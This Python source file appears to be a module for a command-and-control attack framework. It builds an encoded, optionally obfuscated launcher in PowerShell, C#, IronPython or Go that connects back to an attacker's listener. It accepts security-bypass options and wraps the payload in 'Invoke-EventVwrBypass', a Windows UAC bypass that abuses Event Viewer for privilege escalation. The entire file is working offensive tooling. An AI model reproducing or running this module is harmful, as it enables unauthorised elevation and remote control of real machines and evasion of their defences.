from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        listener_name = params["Listener"]
        language = params.get("Language", "powershell")
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        obf = params["Obfuscate"]
        obf_cmd = params["ObfuscateCommand"]
        bypasses = params["Bypasses"]

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            raise ModuleValidationException("Invalid listener: " + listener_name)

        lang = language.lower()

        if lang == "powershell":
            launcher = context.main_menu.stagergenv2.generate_launcher(
                listener_name=listener_name,
                language="powershell",
                encode=True,
                obfuscate=obf,
                obfuscation_command=obf_cmd,
                user_agent=user_agent,
                proxy=proxy,
                proxy_creds=proxy_creds,
                bypasses=bypasses,
            )
        elif lang in ("csharp", "ironpython"):
            launcher = context.main_menu.stagergenv2.generate_exe_oneliner(
                language=lang,
                obfuscate=obf,
                obfuscation_command=obf_cmd,
                encode=True,
                listener_name=listener_name,
            )
        elif lang == "go":
            launcher = context.main_menu.stagergenv2.generate_go_exe_oneliner(
                language=lang,
                obfuscate=obf,
                obfuscation_command=obf_cmd,
                encode=True,
                listener_name=listener_name,
            )
        else:
            raise ModuleValidationException(f"Language '{language}' not supported.")

        if not launcher:
            raise ModuleValidationException("Error in launcher generation.")

        enc_script = launcher.split(" ")[-1]
        script_end = f'Invoke-EventVwrBypass -Command "{enc_script}"'

        return context.finish(script_end)
